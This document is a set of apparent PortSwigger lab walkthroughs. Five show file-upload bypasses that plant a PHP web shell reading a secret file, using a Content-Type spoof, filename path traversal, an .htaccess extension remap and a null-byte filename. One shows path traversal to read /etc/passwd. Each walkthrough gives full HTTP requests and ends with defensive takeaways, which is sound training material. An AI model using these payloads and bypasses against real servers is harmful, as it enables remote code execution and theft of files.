### [PS-FU-01] Remote code execution via web shell upload

**Scenario:** The application provides an avatar image upload feature (`wiener:peter`) with no validation on uploaded filenames, file types, or contents before storing files on the server's filesystem. Because uploaded files are saved in a web-accessible directory where PHP scripts are executed by the server, uploading a PHP web shell lets you read `/home/carlos/secret` and solve the lab.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a normal image as your avatar, and return to the account page so the avatar loads.
2. In Burp **Proxy > HTTP history**, filter by **Images** (or locate the avatar `GET` request) and send it to Repeater to confirm the upload path (`GET /files/avatars/<filename>`):

```http
GET /files/avatars/avatar.jpg HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload function:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

4. In Burp Repeater, update the request path to `/files/avatars/exploit.php` and send the request so the server executes the script and returns the secret in the response body, then submit it in the lab banner:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Unrestricted file uploads combined with execution permissions in the storage directory allow attackers to deploy server-side web shells and achieve remote code execution. Validate file types using strict allowlists, store uploads outside the web root or disable script execution in upload directories, and serve user files safely.

---

### [PS-FU-02] Web shell upload via Content-Type restriction bypass

**Scenario:** The application's avatar upload function validates uploaded files solely by checking the `Content-Type` header in the `multipart/form-data` request (allowing image MIME types such as `image/jpeg` or `image/png`) without inspecting the actual file contents or enforcing an extension allowlist. By intercepting the upload request and spoofing the `Content-Type` header to `image/jpeg`, a PHP web shell can be uploaded to `/files/avatars/` and executed to read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a legitimate image as your avatar, and confirm its storage path (`/files/avatars/<filename>`) in **Proxy > HTTP history**.
2. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload form—observing that the server initially rejects the upload because the browser sends `Content-Type: application/x-php` (or `application/octet-stream`):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. Locate the rejected `POST /my-account/avatar` request in **Proxy > HTTP history**, send it to Repeater, and modify the `Content-Type` header of the `avatar` multipart part from `application/x-php` to `image/jpeg`, then send the request:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/avatars/exploit.php` in Burp Repeater (or your browser) to execute the uploaded script, read `/home/carlos/secret` from the response body, and submit the solution:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Trusting client-supplied `Content-Type` headers is ineffective because MIME headers in `multipart/form-data` requests are trivial to forge. Validate uploaded files on the server by checking magic bytes/file signatures, enforcing strict file extension allowlists, renaming uploaded files, and disabling script execution in upload directories.

---

### [PS-FU-03] Web shell upload via path traversal

**Scenario:** The avatar upload feature (`wiener:peter`) stores uploaded files in `/files/avatars/` where script execution is blocked, so requesting `/files/avatars/exploit.php` returns plain text rather than executing PHP. However, the server processes path traversal sequences in the `filename` attribute after stripping raw `../` sequences—allowing URL-encoded traversal (`..%2fexploit.php`) to write the file into the parent `/files/` directory where execution is permitted and read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`), upload a normal image as your avatar, return to your account page, and locate the `GET /files/avatars/<image>` and `POST /my-account/avatar` requests in Burp **Proxy > HTTP history**, sending both to Repeater.
2. Upload a PHP file named `exploit.php` that outputs `/home/carlos/secret`, then request `/files/avatars/exploit.php` in Repeater to confirm the server serves the raw PHP source as plain text instead of executing it:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In the `POST /my-account/avatar` Repeater tab, change `filename="exploit.php"` to `filename="../exploit.php"` and observe that the response reports `avatars/exploit.php` (indicating `../` was stripped), then URL-encode the forward slash as `filename="..%2fexploit.php"` and send:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/exploit.php` (or `/files/avatars/..%2fexploit.php`) in Burp Repeater so the server executes the script from `/files/` and returns Carlos's secret in the response body, then submit it in the lab banner:

```http
GET /files/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Restricting execution only in a specific upload folder fails if path traversal lets files land in a parent or less-restricted directory. Canonicalize and validate filenames safely (or generate server-side filenames), block traversal sequences across all upload paths, and enforce execution restrictions across the entire upload storage tree.

---

### [PS-FU-04] Web shell upload via extension blacklist bypass

**Scenario:** The avatar upload feature (`wiener:peter`) uses an extension blacklist that blocks `.php` but allows `.htaccess` on Apache. By uploading an `.htaccess` file that maps a custom extension (such as `.phtml` or `.php3`) to PHP execution, you can upload and run a web shell to read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`), upload a normal image as your avatar, and check **Proxy > HTTP history** to confirm the upload path (`/files/avatars/<filename>`) and send the `POST /my-account/avatar` request to Repeater.
2. Upload a PHP file named `exploit.php` that reads `/home/carlos/secret` and observe that the application rejects `.php` uploads:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In Repeater's `POST /my-account/avatar` tab, change `filename="exploit.php"` to `filename=".htaccess"`, set its `Content-Type` to `text/plain`, and set the body to map a custom extension (such as `.l33t`) to PHP execution:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .l33t
------WebKitFormBoundary12345--

```

4. Change `filename=".htaccess"` back to `filename="exploit.l33t"` (with the PHP payload in the body), send the upload, and then request `/files/avatars/exploit.l33t` in Repeater to read `/home/carlos/secret` from the response body:

```http
GET /files/avatars/exploit.l33t HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Extension blacklists fail when attackers can upload server configuration files like `.htaccess` to remap custom extensions to active script handlers. Use a strict server-side allowlist of safe file extensions, block configuration file uploads, and disable script execution in upload directories.

---

### [PS-FU-05] Web shell upload via obfuscated file extension

**Scenario:** The application's avatar upload feature (`wiener:peter`) blocks direct `.php` uploads using an extension blacklist, but a parser or string-handling discrepancy lets an obfuscated filename bypass validation while still resolving as a PHP script on the backend (`exploit.php%00.jpg` truncates after the null byte in low-level filename handling). Uploading this filename to `/files/avatars/` lets you execute the PHP payload and read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a normal image as your avatar, and send the `GET /files/avatars/<image>` and `POST /my-account/avatar` requests from **Proxy > HTTP history** to Repeater.
2. Attempt uploading a PHP file named `exploit.php` that reads `/home/carlos/secret`, confirming the upload is rejected due to the blocked extension:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In the `POST /my-account/avatar` Repeater tab, change `filename="exploit.php"` to `filename="exploit.php%00.jpg"` so the trailing `.jpg` passes extension checks while the null byte (`%00`) truncates the filename during backend processing:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="exploit.php%00.jpg"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/avatars/exploit.php` in Burp Repeater so the server executes the uploaded script, read `/home/carlos/secret` from the response body, and submit it in the lab banner:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** String-parsing mismatches between validation logic and filesystem/execution handlers let obfuscated filenames (such as null-byte truncation or trailing/extra extensions) slip past blacklists. Enforce strict allowlists on normalized filenames, generate safe random storage names server-side, and disable script execution in upload directories.

---

### [PS-PT-01] File path traversal, simple case

**Scenario:** The application's product image endpoint (`GET /image?filename=<file>`) reads files from a base image directory on disk by directly appending user input without validation or path canonicalization. Stepping up parent directories in the `filename` parameter lets the server resolve paths outside the intended image folder and return arbitrary files such as `/etc/passwd`.

**Solution:**

1. Browse the shop application with Burp Suite proxying traffic, and locate a `GET /image?filename=...` request in **Proxy > HTTP history** (ensuring image requests are not hidden by the display filter).
2. Send the image request to Burp Repeater and modify the `filename` query parameter to traverse up from the image directory to the filesystem root and read `/etc/passwd`:

```http
GET /image?filename=<conceptual_placeholder> HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Observe how the backend concatenates `filename` onto its image folder path and resolves the resulting path on disk:

```text
/var/www/images/<conceptual_placeholder>

```

4. Inspect the response body in Repeater to confirm the contents of `/etc/passwd` are returned, completing the lab.

> **Key Takeaway:** Passing unvalidated user input into filesystem operations allows callers to escape the intended base directory and read sensitive files. Defensively, validate input against a strict allowlist and canonicalize the resolved path to verify it remains inside the expected base directory.